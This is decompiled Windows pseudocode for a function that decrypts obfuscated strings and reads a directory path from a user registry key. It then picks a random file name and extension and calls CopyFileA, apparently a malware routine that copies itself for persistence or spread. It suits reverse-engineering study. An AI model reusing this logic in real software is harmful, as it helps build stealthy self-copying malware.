extern char g_2e3268;
extern char g_2e3280;
extern char g_2e3288;
extern char g_2e328c;
extern char g_2e3290;
extern char g_2e3294;
extern char g_2e3298;
extern char g_2e329c;
extern char g_2e32a0;
extern char g_2e32a4;
extern char g_2e32a8;
extern char g_2e32ac;
extern char g_2e391c;
extern char g_2e9959;
extern unsigned int g_2e9965;
extern char g_2e99c5;
extern char g_2e99c9;
extern char g_2e99fc;

void VM_1()
{
    unsigned int v0;  // [bp-0x19c]
    int tmp_73;  // tmp #73
    int tmp_256;  // tmp #256
    unsigned int v1;  // [bp-0x198]
    unsigned int v2;  // [bp-0x190]
    char *v3;  // [bp-0x18c]
    unsigned int v4;  // [bp-0x188]
    char v5;  // [bp-0x170]
    char v6;  // [bp-0x16c]
    char v7;  // [bp-0x168]
    char v8;  // [bp-0x129]
    unsigned int v9;  // [bp-0x128]
    char v10;  // [bp-0x28]
    char *v12;  // eax
    unsigned int v13;  // eax
    unsigned int v14;  // eax
    unsigned int v15;  // ecx
    unsigned int v16;  // eax
    unsigned int v17;  // ecx
    unsigned int v18;  // eax
    unsigned int v19;  // d
    unsigned int v20;  // id
    unsigned int v21;  // ac
    unsigned int v22;  // edx
    unsigned int v23;  // d
    unsigned int v24;  // id
    unsigned int v25;  // ac
    unsigned int v26;  // eax
    unsigned int v27;  // d
    unsigned int v28;  // id
    unsigned int v29;  // ac
    unsigned int v30;  // eax
    unsigned int v31;  // eax
    unsigned int v32;  // eax

    v12 = GetTickCount();
    srand(v12);
    memset(&v7, NULL, 0x40);
    memset(&v10, NULL, 0x20);
    CiphStr(&v7, &g_2e3268);
    CiphStr(&v10, &g_2e3280);
    memset(&v9, NULL, 0x100);
    v13 = RegOpenKeyExA(0x80000001, &v7, 0, 1, &v5);
    if ((((char)[D] x86g_calculate_eflags_all(0xf<32>, eax<4>, 0x0<32>, 0x0<32>) | 2) & 64))
    {
        v14 = RegQueryValueExA(*((int *)&v5), &v10, NULL, NULL, &v9, &v6);
        g_2e99c5 = v14;
        if ((((char)[D] x86g_calculate_eflags_all(0xf<32>, Load(addr=0x2e99c5<32>, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 2) & 64))
        {
            RegCloseKey(*((int *)&v5));
            v15 = &v9;
            *((char *)&v15) = v9;
            if (!(((char)[D] x86g_calculate_eflags_all(0x4<32>, ecx<4>, 0x0<32>, 0x0<32>) | 2) & 64))
            {
                v16 = strlen(&v9);
                g_2e99c9 = strlen;
                v17 = &(&v8)[v16];
                *((char *)&v17) = (&v8)[v16];
                g_2e99fc = [D] x86g_calculate_eflags_all(0x4<32>, ecx<4>, 0x2f<32>, 0x0<32>) | 514 | 0x200000;
                if ((((char)[D] x86g_calculate_eflags_all(0x4<32>, ecx<4>, 0x2f<32>, 0x0<32>) | 2) & 64))
                {
                    v18 = strlen(&v9);
                    g_2e99fc = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
                    (&v8)[v18] = 92;
                }
                v19 = (g_2e99fc >> 10 == 1 ? -1 : 1);
                v20 = (g_2e99fc >> 21 == 1 ? 1 : 0);
                v21 = (g_2e99fc >> 18 == 1 ? 1 : 0);
                strlen(&v9);
                v0 = &g_2e3280;
                g_2e9959 = v0;
                v22 = &(&v8)[v9];
                *((char *)&v22) = (&v8)[v9];
                g_2e99fc = [D] x86g_calculate_eflags_all(0x4<32>, edx<4>, 0x5c<32>, 0x0<32>) | 514 | v19 & 0x400 | v20 * 0x200000 & 0x200000 | v21 * 0x40000 & 0x40000;
                if (!((char)[D] x86g_calculate_eflags_all(0x4<32>, edx<4>, 0x5c<32>, 0x0<32>) & 64))
                {
                    v23 = (g_2e99fc >> 10 == 1 ? -1 : 1);
                    v24 = (g_2e99fc >> 21 == 1 ? 1 : 0);
                    v25 = (g_2e99fc >> 18 == 1 ? 1 : 0);
                    v26 = strcat(g_2e9959 - 292, &g_2e3288);
                    v1 = v26;
                    g_2e99c9 = v1;
                    g_2e99fc = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v23 & 0x400 | v24 * 0x200000 & 0x200000 | v25 * 0x40000 & 0x40000;
                }
                v27 = (g_2e99fc >> 10 == 1 ? -1 : 1);
                v28 = (g_2e99fc >> 21 == 1 ? 1 : 0);
                v29 = (g_2e99fc >> 18 == 1 ? 1 : 0);
                v30 = rand();
                v2 = v30;
                g_2e9959 = g_2e99c9;
                g_2e99c5 = v2 & 2147483655;
                if ((((char)[D] x86g_calculate_eflags_all(0xf<32>, And(Load(addr=stack_base-400, size=4, endness=Iend_LE), 0x80000007<32>), 0x0<32>, 0x0<32>) | 2 | (char)v27 & 0 | (char)(v28 << 21) & 0 | (char)(v29 << 18) & 0) & 128))
                    g_2e99c5 = (g_2e99c5 - 1 | -0x8) + 1;
                v31 = strlen(g_2e9959 - 292);
                strcpy(v31 + g_2e9959 + -292, (&g_2e391c)[g_2e99c5]);
                strcat(&v9, &g_2e328c);
                v32 = rand();
                v4 = 0x239700;
                g_2e9965 = (v32 >> 31 CONCAT v4) /m 6 >> 32;
                if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Conv(64->32, ((((eax<4> >>a 0x1f<8>) CONCAT Load(addr=stack_base-392, size=4, endness=Iend_LE)) DivMods 0x6<64>) >> 0x20<8>)), 0x0<32>, 0x0<32>) & 64))
                {
LABEL_353337363630303332323039323930:
                    strcat(&v9, &g_2e3290);
                    v3 = &g_2e3294;
                }
                else
                {
                    tmp_73 = g_2e9965;
                    g_2e9965 = g_2e9965 - 1;
                    if (!(!([D] x86g_calculate_eflags_all(0x6<32>, t73, 0x1<32>, 0x0<32>) & 64)))
                        goto LABEL_353337363630303332323039323930;
                    tmp_256 = g_2e9965;
                    g_2e9965 = g_2e9965 - 1;
                    if (((char)[D] x86g_calculate_eflags_all(0x6<32>, t256, 0x1<32>, 0x0<32>) & 64))
                    {
LABEL_353436333739333331323737373930:
                        strcat(&v9, &g_2e3298);
                        v3 = &g_2e329c;
                    }
                    else
                    {
                        tmp_73 = g_2e9965;
                        g_2e9965 = g_2e9965 - 1;
                        if (!(!([D] x86g_calculate_eflags_all(0x6<32>, t73, 0x1<32>, 0x0<32>) & 64)))
                            goto LABEL_353436333739333331323737373930;
                        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x2e9965<32>, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) & 64))
                        {
                            strcat(&v9, &g_2e32a0);
                            v3 = &g_2e32a4;
                        }
                        else
                        {
                            strcat(&v9, &g_2e32a8);
                            v3 = &g_2e32ac;
                        }
                    }
                }
                strcat(&v9, v3);
                CopyFileA(*((int *)(-368 + v9)), &v9, 1);
            }
        }
    }
    return;
}
